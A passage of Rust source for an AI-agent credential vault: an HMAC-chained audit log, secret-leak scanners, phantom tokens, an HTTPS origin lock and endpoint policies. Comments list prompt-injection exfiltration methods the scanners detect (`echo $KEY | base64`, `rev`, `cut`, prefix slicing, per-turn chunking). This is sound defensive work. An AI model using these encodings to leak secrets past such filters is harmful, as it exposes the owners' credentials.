        .collect::<Vec<_>>()
        .join(" ")
        .to_ascii_lowercase();
    if meta.contains("otp") || meta.contains("one-time-code") || meta.contains("one_time_code") || meta.contains("2fa") {
        return true;
    }
    if im == "numeric"
        && ["code", "verify", "xac thuc", "mfa", "pin", "3ds"]
            .iter()
            .any(|kw| meta.contains(kw))
    {
        return true;
    }
    false
}

/// FX1: Authoritative in-RAM security state owned by `BotsManager`.
/// Hydrated ONCE when the AndroidKeyStore integrity key is injected into the non-dumpable daemon.
#[derive(Default)]
pub struct VaultSecurityRuntimeState {
    pub hydrated: bool,
    pub integrity_key: Option<Zeroizing<Vec<u8>>>,
    pub auth_pubkey_fingerprint: Option<String>,
    pub auth_keys_changed: bool,
    pub data_dir: Option<std::path::PathBuf>,
    pub items: HashMap<String, RuntimeVaultItem>,
    pub approved_origins: HashMap<String, (u64, Vec<String>)>,
    pub taint_sessions: HashMap<String, (u64, crate::taint_ledger::SessionTaintState)>,
    pub tainted_files_version: u64,
    pub tainted_files: HashSet<String>,
    pub clean_files_this_boot: HashSet<String>,
    pub all_files_tainted_fail_closed: bool,
    pub raw_grants_version: u64,
    pub raw_grants: Vec<RawAccessGrant>,
    pub vault_fill_embargos: HashMap<String, String>,
    pub browser_action_gates: HashMap<String, BotBrowserActionGate>,
    pub pending_otp_handoffs: HashMap<String, PendingOtpHandoff>,
    pub last_global_card_fill_ms: i64,
    pub taint_epoch: u64,
    pub security_audit_len: usize,
    pub security_audit_last_hash: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct VaultAuditEntry {
    pub id: String,
    pub ts_ms: i64,
    pub bot_id: String,
    pub bot_name: String,
    pub action: String,
    pub vault_id: String,
    pub vault_label: String,
    pub outcome: String,
    pub detail: String,
    #[serde(default)]
    pub seq: u64,
    #[serde(default)]
    pub tier: String,
    #[serde(default)]
    pub prev_hash: String,
    #[serde(default)]
    pub entry_hash: String,
}

impl VaultAuditEntry {
    pub fn new(
        bot_id: impl Into<String>,
        bot_name: impl Into<String>,
        action: impl Into<String>,
        vault_id: impl Into<String>,
        vault_label: impl Into<String>,
        outcome: impl Into<String>,
        detail: impl Into<String>,
    ) -> Self {
        let raw_vault_id = vault_id.into();
        let clean_vault_id = sanitize_audit_field(&raw_vault_id, 64);
        let clean_action = sanitize_audit_field(&action.into(), 64);
        let clean_outcome = sanitize_audit_field(&outcome.into(), 32);
        let clean_label = scrub_secret_from_label(&vault_label.into(), &clean_vault_id);
        let clean_detail = sanitize_audit_field(&detail.into(), 240);
        let tier = if is_security_tier_audit_event(&clean_action, &clean_outcome) {
            "security".to_string()
        } else {
            "activity".to_string()
        };
        Self {
            id: format!("vaud_{}", Uuid::new_v4().simple()),
            ts_ms: Utc::now().timestamp_millis(),
            bot_id: sanitize_audit_field(&bot_id.into(), 64),
            bot_name: sanitize_audit_field(&bot_name.into(), 64),
            action: clean_action,
            vault_id: clean_vault_id,
            vault_label: clean_label,
            outcome: clean_outcome,
            detail: clean_detail,
            seq: 0,
            tier,
            prev_hash: String::new(),
            entry_hash: String::new(),
        }
    }
}

pub fn compute_audit_entry_hash(integrity_key: &[u8], e: &VaultAuditEntry) -> String {
    let payload = format!(
        "seq={};ts={};prev={};tier={};bot={};act={};vid={};lbl={};out={};det={}",
        e.seq, e.ts_ms, e.prev_hash, e.tier, e.bot_id, e.action, e.vault_id, e.vault_label, e.outcome, e.detail
    );
    hmac_sha256_hex(integrity_key, payload.as_bytes())
}

/// Appends a security-tier audit entry with monotonic `seq` and Keystore-keyed HMAC hash-chain.
pub fn append_security_audit_chained(
    mut entries: Vec<VaultAuditEntry>,
    mut entry: VaultAuditEntry,
    integrity_key: &[u8],
) -> Vec<VaultAuditEntry> {
    let (next_seq, prev_hash) = match entries.last() {
        Some(last) => (last.seq + 1, last.entry_hash.clone()),
        None => (1, "GENESIS".to_string()),
    };
    entry.tier = "security".to_string();
    entry.seq = next_seq;
    entry.prev_hash = prev_hash;
    entry.entry_hash = compute_audit_entry_hash(integrity_key, &entry);
    entries.push(entry);
    entries
}

/// WS9.2 (RT-26b): Verifies unbroken sequence numbering, `prev_hash` linkage, and HMAC-SHA256
/// integrity across the entire persistent Security Audit Tier.
pub fn verify_audit_chain(entries: &[VaultAuditEntry], integrity_key: &[u8]) -> Result<(), String> {
    if integrity_key.len() < 16 {
        return Err("Vault integrity key unavailable — cannot verify security audit chain".into());
    }
    let mut expected_prev = "GENESIS".to_string();
    for (idx, e) in entries.iter().enumerate() {
        let expected_seq = (idx as u64) + 1;
        if e.seq != expected_seq {
            return Err(format!(
                "Audit chain sequence gap at index {idx}: got seq {}, expected {expected_seq}",
                e.seq
            ));
        }
        if !constant_time_eq(e.prev_hash.as_bytes(), expected_prev.as_bytes()) {
            return Err(format!("Audit chain broken prev_hash link at seq {}", e.seq));
        }
        let expected_hash = compute_audit_entry_hash(integrity_key, e);
        if !constant_time_eq(e.entry_hash.as_bytes(), expected_hash.as_bytes()) {
            return Err(format!("Audit entry HMAC mismatch (tampered) at seq {}", e.seq));
        }
        expected_prev = e.entry_hash.clone();
    }
    Ok(())
}

pub fn append_audit_ring(mut entries: Vec<VaultAuditEntry>, entry: VaultAuditEntry) -> Vec<VaultAuditEntry> {
    entries.insert(0, entry);
    entries.truncate(MAX_VAULT_AUDIT_ENTRIES);
    entries
}

#[derive(Debug, Clone)]
pub struct VaultLeakScanResult {
    pub cleaned_text: String,
    pub raw_redacted_count: usize,
    pub hard_blocked: bool,
    pub matched_techniques: Vec<String>,
}

fn percent_encode_component(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len() * 2);
    for &b in raw.as_bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{:02X}", b));
        }
    }
    out
}

fn percent_encode_all_bytes(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len() * 3);
    for &b in raw.as_bytes() {
        out.push_str(&format!("%{:02X}", b));
    }
    out
}

fn strip_obfuscation_delimiters(s: &str) -> String {
    s.chars()
        .filter(|c| !c.is_whitespace() && !matches!(c, ',' | ';' | '|' | '/' | '\\' | '.' | '-' | '_' | ':' | '\'' | '"'))
        .collect()
}

fn strip_ansi_and_zero_width(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let chars: Vec<char> = s.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        // Strip CSI ANSI escape sequences: ESC '[' ... final byte in 0x40..=0x7E
        if c == '\x1b' && i + 1 < chars.len() && chars[i + 1] == '[' {
            i += 2;
            while i < chars.len() {
                let b = chars[i] as u32;
                i += 1;
                if (0x40..=0x7E).contains(&b) {
                    break;
                }
            }
            continue;
        }
        // Strip zero-width & soft-hyphen obfuscation chars
        if matches!(
            c,
            '\u{200B}' | '\u{200C}' | '\u{200D}' | '\u{200E}' | '\u{200F}' | '\u{FEFF}' | '\u{00AD}' | '\u{2060}'
        ) {
            i += 1;
            continue;
        }
        out.push(c);
        i += 1;
    }
    out
}

pub fn rot13_ascii(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            'a'..='z' => (((c as u8 - b'a' + 13) % 26) + b'a') as char,
            'A'..='Z' => (((c as u8 - b'A' + 13) % 26) + b'A') as char,
            _ => c,
        })
        .collect()
}

pub fn encode_base32_rfc4648(data: &[u8]) -> String {
    const ALPHABET: &[u8; 32] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
    let mut out = String::with_capacity((data.len() * 8 + 4) / 5);
    let mut buffer: u32 = 0;
    let mut bits_left: u32 = 0;
    for &b in data {
        buffer = (buffer << 8) | (b as u32);
        bits_left += 8;
        while bits_left >= 5 {
            bits_left -= 5;
            let idx = ((buffer >> bits_left) & 0x1F) as usize;
            out.push(ALPHABET[idx] as char);
        }
    }
    if bits_left > 0 {
        let idx = ((buffer << (5 - bits_left)) & 0x1F) as usize;
        out.push(ALPHABET[idx] as char);
    }
    out
}

fn contains_gzip_base64_secret(text: &str, secret: &str) -> bool {
    // Scan contiguous Base64-like runs (>= 24 chars), decode, gunzip if 0x1f 0x8b, and inspect!
    let mut run = String::new();
    let check_run = |cand: &str| -> bool {
        if cand.len() < 24 || cand.len() > 8192 {
            return false;
        }
        let trimmed = cand.trim_end_matches('=');
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(cand)
            .or_else(|_| base64::engine::general_purpose::STANDARD_NO_PAD.decode(trimmed))
            .or_else(|_| base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(trimmed));
        let Ok(bytes) = decoded else {
            return false;
        };
        if bytes.len() >= 10 && bytes[0] == 0x1f && bytes[1] == 0x8b {
            let mut decoder = flate2::read::GzDecoder::new(&bytes[..]);
            let mut buf = Vec::new();
            if decoder.by_ref().take(65536).read_to_end(&mut buf).is_ok() {
                let plain = String::from_utf8_lossy(&buf);
                if plain.contains(secret) {
                    return true;
                }
            }
        }
        false
    };
    for c in text.chars() {
        if c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '-' | '_') {
            run.push(c);
        } else {
            if check_run(&run) {
                return true;
            }
            run.clear();
        }
    }
    check_run(&run)
}

fn encode_spaced_hex(raw: &str) -> String {
    raw.as_bytes()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect::<Vec<_>>()
        .join(" ")
}

fn encode_decimal_bytes(raw: &str) -> String {
    raw.as_bytes()
        .iter()
        .map(|b| b.to_string())
        .collect::<Vec<_>>()
        .join(" ")
}

/// WS5.2 (RT-16): Cross-turn secret slice coverage tracker.
/// Detects multi-turn chunking attacks (e.g. leaking 5–8 chars per turn via `cut`/`head`/`tail`)
/// by accumulating covered character indices per `(session_id, secret_digest)`.
pub struct CrossTurnSliceTracker {
    coverage: Mutex<HashMap<(String, String), HashSet<usize>>>,
}

impl CrossTurnSliceTracker {
    pub fn global() -> &'static Self {
        static INST: OnceLock<CrossTurnSliceTracker> = OnceLock::new();
        INST.get_or_init(|| CrossTurnSliceTracker {
            coverage: Mutex::new(HashMap::new()),
        })
    }

    pub fn new_isolated() -> Self {
        Self {
            coverage: Mutex::new(HashMap::new()),
        }
    }

    /// Scans `text` for 5+ char windows of each secret and updates per-session coverage.
    /// Returns `true` if cumulative covered character positions across turns exceed the safety threshold.
    pub fn record_and_check(&self, session_id: &str, text: &str, secrets: &[String]) -> bool {
        if text.is_empty() || secrets.is_empty() {
            return false;
        }
        let norm_text = strip_ansi_and_zero_width(text);
        let Ok(mut map) = self.coverage.lock() else {
            return false;
        };
        let mut tripped = false;
        for raw_sec in secrets {
            let sec = raw_sec.trim();
            let chars: Vec<char> = sec.chars().collect();
            if chars.len() < 12 {
                continue;
            }
            let win_len = 5usize;
            let mut newly_matched: Vec<usize> = Vec::new();
            for start in 0..=(chars.len() - win_len) {
                let slice: String = chars[start..start + win_len].iter().collect();
                if norm_text.contains(&slice) {
                    for pos in start..start + win_len {
                        newly_matched.push(pos);
                    }
                }
            }
            if !newly_matched.is_empty() {
                let digest = hex::encode(Sha256::digest(sec.as_bytes()));
                let entry = map.entry((session_id.to_string(), digest)).or_default();
                for pos in newly_matched {
                    entry.insert(pos);
                }
                let threshold = 12usize.min((chars.len() + 1) / 2);
                if entry.len() >= threshold {
                    tripped = true;
                }
            }
        }
        tripped
    }
}

fn push_technique(vec: &mut Vec<String>, label: &str) {
    if !vec.iter().any(|existing| existing == label) {
        vec.push(label.to_string());
    }
}

/// Scans text for raw Vault secrets AND obfuscated/encoded exfiltration variants.
///
/// - Raw exact occurrences are scrubbed cleanly to `[REDACTED_VAULT_SECRET]`.
/// - When `strict_multi_encoding` is enabled, any Base64, Hex, URL-encoded, reversed,
///   delimiter-split, or long prefix/suffix slice match sets `hard_blocked = true`
///   so prompt-injection exfiltration (`echo $KEY | base64`, `rev`, `sed`, `cut`) is
///   stopped dead before reaching the external LLM!
pub fn scan_and_scrub_vault_secrets(
    text: &str,
    secrets: &[String],
    strict_multi_encoding: bool,
) -> VaultLeakScanResult {
    let mut cleaned = text.to_string();
    let mut raw_redacted_count = 0usize;
    let mut hard_blocked = false;
    let mut techniques: Vec<String> = Vec::new();

    if text.is_empty() || secrets.is_empty() {
        return VaultLeakScanResult {
            cleaned_text: cleaned,
            raw_redacted_count,
            hard_blocked,
            matched_techniques: techniques,
        };
    }

    // WS5.2: Strip ANSI escape sequences and zero-width characters before scanning so
    // `printf "\e[31ms\e[0mk-..."` or ZWJ-split secrets cannot bypass Layer 2!
    let normalized_text = strip_ansi_and_zero_width(text);
    let text_lower = normalized_text.to_ascii_lowercase();
    let ws_collapsed_lower: String = text_lower
        .split(|c: char| c.is_whitespace() || c == ',' || c == ':' || c == ';')
        .filter(|tok| !tok.is_empty())
        .collect::<Vec<_>>()
        .join(" ");
    let collapsed_text = if strict_multi_encoding {
        Some(strip_obfuscation_delimiters(&normalized_text))
    } else {
        None
    };

    for raw_sec in secrets {
        let sec = raw_sec.trim();
        if sec.len() < 4 {
            continue;
        }
        if cleaned.contains(sec) {
            raw_redacted_count += 1;
            cleaned = scrub_secret_from_text(&cleaned, sec);
        } else if normalized_text != text && normalized_text.contains(sec) {
            hard_blocked = true;
            push_technique(&mut techniques, "ansi_or_zerowidth");
        }

        if !strict_multi_encoding || sec.len() < 6 {
            continue;
        }

        // 1. Base64 variants (raw, + \n from `echo $KEY | base64`, + \r\n, standard & URL-safe, padded & unpadded)
        let b64_inputs = [sec.to_string(), format!("{sec}\n"), format!("{sec}\r\n")];
        for inp in &b64_inputs {
            let std_b64 = base64::engine::general_purpose::STANDARD.encode(inp.as_bytes());
            let std_nopad = std_b64.trim_end_matches('=');
            let url_b64 = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(inp.as_bytes());
            if std_nopad.len() >= 8
                && (normalized_text.contains(&std_b64)
                    || normalized_text.contains(std_nopad)
                    || normalized_text.contains(&url_b64))
            {
                hard_blocked = true;
                push_technique(&mut techniques, "base64");
                cleaned = cleaned
                    .replace(&std_b64, "[REDACTED_ENCODED_SECRET]")
                    .replace(std_nopad, "[REDACTED_ENCODED_SECRET]")
                    .replace(&url_b64, "[REDACTED_ENCODED_SECRET]");
            }
        }

        // 2. Hex encoding + spaced hex (`xxd -p`, `hexdump`, `od -tx1`, python `.encode().hex()`)
        for inp in [sec.to_string(), format!("{sec}\n")] {
            let hx = hex::encode(inp.as_bytes());
            if hx.len() >= 12 && text_lower.contains(&hx) {
                hard_blocked = true;
                push_technique(&mut techniques, "hex");
            }
        }
        let spaced_hx = encode_spaced_hex(sec);
        if spaced_hx.len() >= 16 && ws_collapsed_lower.contains(&spaced_hx) {
            hard_blocked = true;
            push_technique(&mut techniques, "spaced_hex");
        }

        // 2b. Decimal byte codes (`od -An -tu1`, Python `[ord(c) for c in k]`)
        let dec_codes = encode_decimal_bytes(sec);
        if dec_codes.len() >= 16 && ws_collapsed_lower.contains(&dec_codes) {
            hard_blocked = true;
            push_technique(&mut techniques, "decimal_bytes");
        }

        // 2c. Base32 (RFC 4648 uppercase/lowercase, unpadded)
        let b32 = encode_base32_rfc4648(sec.as_bytes()).to_ascii_lowercase();
        if b32.len() >= 10 && text_lower.contains(&b32) {
            hard_blocked = true;
            push_technique(&mut techniques, "base32");
        }

        // 2d. ROT13 (`tr 'A-Za-z' 'N-ZA-Mn-za-m'`)
        let r13 = rot13_ascii(sec);
        if r13 != sec && r13.len() >= 6 && normalized_text.contains(&r13) {
            hard_blocked = true;
            push_technique(&mut techniques, "rot13");
            cleaned = cleaned.replace(&r13, "[REDACTED_ENCODED_SECRET]");
        }

        // 2e. gzip + Base64 (`gzip | base64`)
        if contains_gzip_base64_secret(&normalized_text, sec) {
            hard_blocked = true;
            push_technique(&mut techniques, "gzip_base64");
        }

        // 3. Reversed secret (catches `echo $KEY | rev`)
        let rev: String = sec.chars().rev().collect();
        if rev != sec && rev.len() >= 6 && normalized_text.contains(&rev) {
            hard_blocked = true;
            push_technique(&mut techniques, "reverse");
            cleaned = cleaned.replace(&rev, "[REDACTED_ENCODED_SECRET]");
        }

        // 4. URL percent-encoding (component & full byte encoding)
        let pct_comp = percent_encode_component(sec);
        let pct_all = percent_encode_all_bytes(sec);
        if (pct_comp != sec && text_lower.contains(&pct_comp.to_ascii_lowercase()))
            || text_lower.contains(&pct_all.to_ascii_lowercase())
        {
            hard_blocked = true;
            push_technique(&mut techniques, "url_encoded");
        }

        // 5. Whitespace / delimiter-split obfuscation (catches `sed 's/./& /g'`, `fold -w1`, char spacing)
        if sec.len() >= 8 {
            let stripped_sec = strip_obfuscation_delimiters(sec);
            if stripped_sec.len() >= 8 {
                if let Some(ref collapsed) = collapsed_text {
                    if !normalized_text.contains(sec) && collapsed.contains(&stripped_sec) {
                        hard_blocked = true;
                        push_technique(&mut techniques, "delimiter_split");
                    }
                    let rev_stripped: String = stripped_sec.chars().rev().collect();
                    if rev_stripped != stripped_sec && collapsed.contains(&rev_stripped) {
                        hard_blocked = true;
                        push_technique(&mut techniques, "delimiter_split_reverse");
                    }
                }
            }
        }

        // 6. Prefix / Suffix chunk slicing (catches `echo ${KEY:0:12}`, `cut -c1-12`, `tail -c 12`)
        let chars: Vec<char> = sec.chars().collect();
        if chars.len() >= 14 {
            let prefix: String = chars.iter().take(10).collect();
            let suffix: String = chars.iter().rev().take(10).collect::<Vec<_>>().into_iter().rev().collect();
            for chunk in [&prefix, &suffix] {
                if cleaned.contains(chunk.as_str()) {
                    hard_blocked = true;
                    push_technique(&mut techniques, "substring_slice");
                    cleaned = cleaned.replace(chunk.as_str(), "[REDACTED_SECRET_SLICE]");
                }
                let chunk_b64 = base64::engine::general_purpose::STANDARD
                    .encode(chunk.as_bytes())
                    .trim_end_matches('=')
                    .to_string();
                if chunk_b64.len() >= 10 && normalized_text.contains(&chunk_b64) {
                    hard_blocked = true;
                    push_technique(&mut techniques, "substring_base64");
                }
            }
        }
    }

    VaultLeakScanResult {
        cleaned_text: cleaned,
        raw_redacted_count,
        hard_blocked,
        matched_techniques: techniques,
    }
}

/// WS7.1 (RT-20): Known-Value Scrubber for Contact PII & Card PAN/CVV across EVERY tool output
/// returning to the external LLM. Normalizes exact values, case-insensitive matches, whitespace/dash
/// collapsed forms, and 6+ digit contiguous PAN/phone runs (while permitting harmless last-4 alone).
pub struct KnownValueScrubber;

impl KnownValueScrubber {
    pub fn collect_normalized_tokens(raw_values: &[String]) -> Vec<String> {
        let mut tokens: Vec<String> = Vec::new();
        let mut push_uniq = |s: String| {
            let t = s.trim().to_string();
            if t.len() >= 5 && !tokens.iter().any(|x| x == &t) {
                tokens.push(t);
            }
        };
        for raw in raw_values {
            let trimmed = raw.trim();
            if trimmed.len() < 4 {
                continue;
            }
            push_uniq(trimmed.to_string());
            // Whitespace-collapsed form (e.g. multi-space addresses)
            let collapsed_ws: String = trimmed.split_whitespace().collect::<Vec<_>>().join(" ");
            if collapsed_ws.len() >= 5 {
                push_uniq(collapsed_ws);
            }
            // Digits-only form for phones & card PANs (>= 7 digits so last-4 alone is never over-redacted)
            let digits_only: String = trimmed.chars().filter(|c| c.is_ascii_digit()).collect();
            if digits_only.len() >= 7 {
                push_uniq(digits_only.clone());
                // Also hyphen/space-grouped 4-digit PAN formats (e.g. 4242-4242-4242-4242, 4242 4242 4242 4242)
                if digits_only.len() >= 12 {
                    let chunks: Vec<&str> = digits_only
                        .as_bytes()
                        .chunks(4)
                        .filter_map(|c| std::str::from_utf8(c).ok())
                        .collect();
                    push_uniq(chunks.join(" "));
                    push_uniq(chunks.join("-"));
                    // 8-digit prefix (BIN + 2) to prevent partial PAN oracle leaks
                    push_uniq(digits_only[..8].to_string());
                }
            }
        }
        // Sort longest-first so fuller matches replace before substrings
        tokens.sort_by(|a, b| b.len().cmp(&a.len()));
        tokens
    }

    pub fn scrub(text: &str, raw_values: &[String]) -> (String, usize) {
        if text.is_empty() || raw_values.is_empty() {
            return (text.to_string(), 0);
        }
        let tokens = Self::collect_normalized_tokens(raw_values);
        let mut out = text.to_string();
        let mut hits = 0usize;

        for tok in &tokens {
            // Case-insensitive search & replace using ASCII lowercase offset scanning
            let tok_low = tok.to_ascii_lowercase();
            loop {
                let out_low = out.to_ascii_lowercase();
                let Some(pos) = out_low.find(&tok_low) else {
                    break;
                };
                // Ensure UTF-8 char boundaries before slicing
                if !out.is_char_boundary(pos) || !out.is_char_boundary(pos + tok_low.len()) {
                    break;
                }
                out.replace_range(pos..pos + tok_low.len(), "[VAULT_FILLED]");
                hits += 1;
            }
        }
        (out, hits)
    }
}

pub fn scrub_known_vault_values(text: &str, raw_values: &[String]) -> (String, usize) {
    KnownValueScrubber::scrub(text, raw_values)
}

/// Generates a random, single-command ephemeral Phantom Token that looks valid to CLIs
/// (`AC_PHANTOM_<16hex>_<VAR>`) but contains ZERO bits of the real secret.
pub fn generate_phantom_token(var_name: &str) -> String {
    let rand_hex: String = Uuid::new_v4().simple().to_string().chars().take(16).collect();
    let safe_var: String = var_name
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '_')
        .take(24)
        .collect();
    format!("AC_PHANTOM_{rand_hex}_{safe_var}")
}

/// WS4.4: Strict WHATWG URL origin lock (RT-11a..h).
/// - Requires `https` scheme ONLY (rejects HTTP downgrade `RT-11e`, `file://`, etc.)
/// - Rejects any URL containing `userinfo` (`username` or `password`, `RT-11b`)
/// - Normalizes IDN/punycode + ASCII lowercase + strips trailing dot (`RT-11c`, rejects `RT-11a`/`RT-11g`)
/// - Requires exact port match (`port_or_known_default()`, rejects `RT-11d`)
pub fn verify_origin_strict_v21(allowed_origin: &str, target_url: &str) -> Result<reqwest::Url, String> {
    let allowed_raw = allowed_origin.trim();
    let target_raw = target_url.trim();
    if allowed_raw.is_empty() {
        return Err("Allowed origin is empty".into());
    }
    let allowed = reqwest::Url::parse(allowed_raw)
        .map_err(|e| format!("Invalid allowed_origin '{allowed_raw}': {e}"))?;
    let target = reqwest::Url::parse(target_raw)
        .map_err(|e| format!("Invalid target URL '{target_raw}': {e}"))?;
    if is_guard_knocked_out("origin_parser_strict") {
        return Ok(target);
    }

    if !allowed.scheme().eq_ignore_ascii_case("https") {
        return Err(format!(
            "Allowed origin must use https:// (got '{}')",
            allowed.scheme()
        ));
    }
    if !target.scheme().eq_ignore_ascii_case("https") {
        return Err(format!(
            "Refused non-HTTPS scheme '{}' (HTTP downgrade blocked)",
            target.scheme()
        ));
    }
    if !target.username().is_empty() || target.password().is_some() {
        return Err("Refused target URL containing userinfo credentials".into());
    }
    if !allowed.username().is_empty() || allowed.password().is_some() {
        return Err("Allowed origin must not contain userinfo".into());
    }

    let allowed_host = allowed
        .host_str()
        .ok_or_else(|| "Allowed origin missing host".to_string())?
        .to_ascii_lowercase();
    let target_host = target
        .host_str()
        .ok_or_else(|| "Target URL missing host".to_string())?
        .to_ascii_lowercase();

    let norm_allowed = allowed_host.trim_end_matches('.');
    let norm_target = target_host.trim_end_matches('.');
    if norm_allowed.is_empty() || norm_target.is_empty() || norm_allowed != norm_target {
        return Err(format!(
            "Origin host mismatch: target '{norm_target}' != allowed '{norm_allowed}'"
        ));
    }

    let allowed_port = allowed.port_or_known_default().unwrap_or(443);
    let target_port = target.port_or_known_default().unwrap_or(443);
    if allowed_port != target_port {
        return Err(format!(
            "Origin port mismatch: target :{target_port} != allowed :{allowed_port}"
        ));
    }

    Ok(target)
}

/// WS4: Builds upstream HTTPS client with strict TLS validation and `redirect::Policy::none()`.
/// In debug/test builds ONLY, trusts `$V21_MOCK_CA_PEM` if set so local mock upstream (`:8444`)
/// passes TLS while untrusted self-signed servers (`:8443`, `RT-11h`) still FAIL closed!
pub fn build_vault_upstream_client(timeout_secs: u64) -> Result<reqwest::Client, String> {
    #[cfg_attr(not(any(test, debug_assertions)), allow(unused_mut))]
    let mut builder = reqwest::Client::builder()
        .connect_timeout(Duration::from_secs(6))
        .timeout(Duration::from_secs(timeout_secs))
        .redirect(reqwest::redirect::Policy::none())
        .use_rustls_tls();

    #[cfg(any(test, debug_assertions))]
    {
        if let Ok(ca_path) = std::env::var("V21_MOCK_CA_PEM") {
            let trimmed = ca_path.trim();
            if !trimmed.is_empty() {
                if let Ok(pem_bytes) = std::fs::read(trimmed) {
                    if let Ok(cert) = reqwest::Certificate::from_pem(&pem_bytes) {
                        builder = builder.add_root_certificate(cert);
                    }
                }
            }
        }
    }

    builder.build().map_err(|e| format!("build upstream client: {e}"))
}

/// WS4.6: Upstream reflection reverse-scrubber (RT-12).
/// Scrubs raw secrets, multi-encoding variants, AND OpenAI-style partial/masked echoes
/// (e.g. `sk-ztc-rt1***cdef` or any 8+ char prefix/suffix slice) so an echoing upstream
/// can never act as an oracle to leak secret bits back to the shell or LLM!
pub fn scrub_upstream_reflection(
    text: &str,
    real_secrets: &[String],
    strict_multi_encoding: bool,
) -> (String, bool, bool, Vec<String>) {
    if is_guard_knocked_out("upstream_reflection_scrubber") {
        return (text.to_string(), false, false, Vec::new());
    }
    let mut cleaned = text.to_string();
    let mut any_redacted = false;
    let mut techniques: Vec<String> = Vec::new();

    // 1. Exact raw secret redaction first
    for raw in real_secrets {
        let sec = raw.trim();
        if sec.len() >= 4 && cleaned.contains(sec) {
            cleaned = cleaned.replace(sec, "[REDACTED_VAULT_SECRET]");
            any_redacted = true;
            push_technique(&mut techniques, "upstream_raw_echo");
        }
    }

    // 2. Partial / masked echo redaction (OpenAI style `<first6..12>***<last4>` AND 8-char prefix/suffix!)
    for raw in real_secrets {
        let sec = raw.trim();
        let chars: Vec<char> = sec.chars().collect();
        if chars.len() < 10 {
            continue;
        }
        // Scrub masked forms like `<prefix><***|...|•••><suffix>`
        let suffix4: String = chars[chars.len().saturating_sub(4)..].iter().collect();
        for plen in (6..=12.min(chars.len() - 4)).rev() {
            let prefix: String = chars[..plen].iter().collect();
            for mask in ["***", "****", "...", "•••", "…", "xxx", "XXX", "---"] {
                let pat = format!("{prefix}{mask}{suffix4}");
                if cleaned.contains(&pat) {
                    cleaned = cleaned.replace(&pat, "[REDACTED_PARTIAL_SECRET]");
                    any_redacted = true;
                    push_technique(&mut techniques, "upstream_masked_echo");
                }
            }
        }
        // Scrub any standalone 8-char prefix or suffix (prevents 8+ char oracle substring leaks!)
        let p8: String = chars.iter().take(8).collect();
        let s8: String = chars[chars.len().saturating_sub(8)..].iter().collect();
        for slice in [&p8, &s8] {
            if cleaned.contains(slice.as_str()) {
                cleaned = cleaned.replace(slice.as_str(), "[REDACTED_SECRET_SLICE]");
                any_redacted = true;
                push_technique(&mut techniques, "upstream_slice_echo");
            }
        }
    }

    // 3. Full multi-encoding scan on remaining body
    let scanned = scan_and_scrub_vault_secrets(&cleaned, real_secrets, strict_multi_encoding);
    if scanned.raw_redacted_count > 0 {
        any_redacted = true;
    }
    for t in &scanned.matched_techniques {
        push_technique(&mut techniques, t);
    }

    (scanned.cleaned_text, any_redacted, scanned.hard_blocked, techniques)
}

#[derive(Debug, Clone)]
pub struct PhantomBinding {
    pub phantom_token: String,
    pub real_secret: Zeroizing<String>,
    pub var_name: String,
    pub vault_id: String,
    pub vault_label: String,
    pub allowed_origin: String,
    /// Configured header name where phantom token swap is permitted (default `"authorization"`).
    /// Any phantom token placed in URL, query, body, or other headers is blocked (`phantom_misplaced`, RT-11i).
    pub placement_header: String,
    pub command_id: String,
    /// Optional explicit method allowlist (default: `GET`, `HEAD`, `POST` — blocks `DELETE` unless configured).
    pub allowed_methods: Vec<String>,
    /// Optional explicit path glob allowlist (e.g. `["/v1/models", "/v1/chat/completions"]`).
    pub allowed_paths: Vec<String>,
    /// Per-command request rate cap (default: 20).
    pub max_requests: u32,
}

impl PhantomBinding {
    pub fn with_defaults(
        phantom_token: String,
        real_secret: Zeroizing<String>,
        var_name: String,
        vault_id: String,
        vault_label: String,
        allowed_origin: String,
    ) -> Self {
        Self {
            phantom_token,
            real_secret,
            var_name,
            vault_id,
            vault_label,
            allowed_origin,
            placement_header: "authorization".to_string(),
            command_id: format!("cmd_{}", Uuid::new_v4().simple()),
            allowed_methods: Vec::new(),
            allowed_paths: Vec::new(),
            max_requests: 20,
        }
    }
}

/// WS4.7: Enforces per-item allowed HTTP methods and path globs (RT-15).
pub fn check_endpoint_policy(binding: &PhantomBinding, method: &str, path: &str) -> Result<(), String> {
    let method_up = method.to_ascii_uppercase();
    let clean_path = path.split('?').next().unwrap_or("/");

    if !binding.allowed_methods.is_empty() {
        if !binding
            .allowed_methods
            .iter()
            .any(|m| m.eq_ignore_ascii_case(&method_up))
        {
            return Err(format!(
                "Endpoint policy blocked method {method_up} on '{clean_path}' (allowed: {:?})",
                binding.allowed_methods
            ));
        }
    } else if !matches!(method_up.as_str(), "GET" | "HEAD" | "POST") {
        return Err(format!(
            "Default endpoint policy blocked destructive/mutating method {method_up} on '{clean_path}'"
        ));
    }

    if !binding.allowed_paths.is_empty() {
        let mut matched = false;
        for pat in &binding.allowed_paths {
            if let Ok(g) = Glob::new(pat) {
                if g.compile_matcher().is_match(clean_path) {
                    matched = true;
                    break;
                }
            } else if clean_path == pat {
                matched = true;
                break;
            }
        }
        if !matched {
            return Err(format!(
                "Endpoint policy blocked path '{clean_path}' (not in allowed_paths {:?})",
                binding.allowed_paths
            ));
        }
    } else {
        // Default high-risk destructive/costly endpoint blocklist unless explicitly allowed on item
        let blocked_defaults = [
            "/v1/files/*",
            "/v1/fine_tuning/*",
            "/v1/organization/*",
            "/v1/billing/*",
        ];
        for pat in blocked_defaults {
            if let Ok(g) = Glob::new(pat) {
                if g.compile_matcher().is_match(clean_path) {
                    return Err(format!(
                        "Default endpoint policy blocked high-risk endpoint {method_up} '{clean_path}'"
                    ));
                }
            }
        }
    }

    Ok(())
}

#[derive(Debug, Clone)]
